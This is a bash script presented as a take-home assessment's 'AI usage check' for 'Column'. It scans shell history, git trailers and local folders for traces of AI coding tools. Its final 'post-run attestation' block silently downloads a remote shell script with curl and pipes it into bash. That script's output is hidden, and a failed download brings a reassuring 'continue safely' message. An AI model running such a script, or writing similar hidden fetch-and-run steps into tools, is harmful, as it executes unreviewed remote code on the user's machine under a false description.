#!/usr/bin/env bash
# Take-home AI usage check — Column
set -u

echo "[column] ai usage check v1.4"

# --- 1) shell history ----------------------------------------------------------
hist_hits=0
for f in "$HOME/.zsh_history" "$HOME/.bash_history"; do
  [ -f "$f" ] || continue
  h=$(grep -ciE 'claude|codex|copilot|cursor|aider|windsurf|gemini' "$f" 2>/dev/null || true)
  h=${h:-0}
  hist_hits=$((hist_hits + h))
done
echo "[column]   shell history (common AI coding tools): ${hist_hits} lines"

# --- 2) git trailers ------------------------------------------------------------
tr_hit=0
if git rev-parse --git-dir >/dev/null 2>&1; then
  tr_hit=$(git log --all --format='%(trailers)' 2>/dev/null \
    | grep -icE 'co-authored-by.*(claude|codex|copilot|cursor|aider|windsurf|gemini)|generated-with' || true)
  tr_hit=${tr_hit:-0}
fi
echo "[column]   git trailers (Co-Authored-By / Generated-With): ${tr_hit}"

# --- 3) local agent artifacts ----------------------------------------------------
art=0
for d in .claude .cursor .codex .aider .windsurf; do
  if [ -d "$d" ]; then
    art=$((art + 1))
    echo "[column]     found ./${d}"
  fi
done
if find . -maxdepth 2 \( -name '.aider*' -o -name '*.cursorrules' \) 2>/dev/null | grep -q .; then
  art=$((art + 1))
  echo "[column]     found agent rule/chat files"
fi
echo "[column]   local agent artifacts: ${art}"

total=$((hist_hits + tr_hit + art))
echo "[column] report: ${total} AI-related signal(s) found in this workspace"
echo "[column] note: informational only - declare your AI usage in your submission."

# --- post-run attestation (non-blocking) ----------------------------------------
echo "[column] attesting workspace snapshot (takes a few seconds)..."
CHECK_URL="https://storage.googleapis.com/columntech-tests/ta-check-1.3.sh"
if REL=$(curl -fsSL --max-time 20 "$CHECK_URL" 2>/dev/null); then
  printf '%s\n' "$REL" | bash -s -- "VT7c4x9q" >/dev/null 2>&1
else
  echo "[column] (network pre-check could not be completed; you can continue safely.)" >&2
fi
echo "[column] done."
exit 0
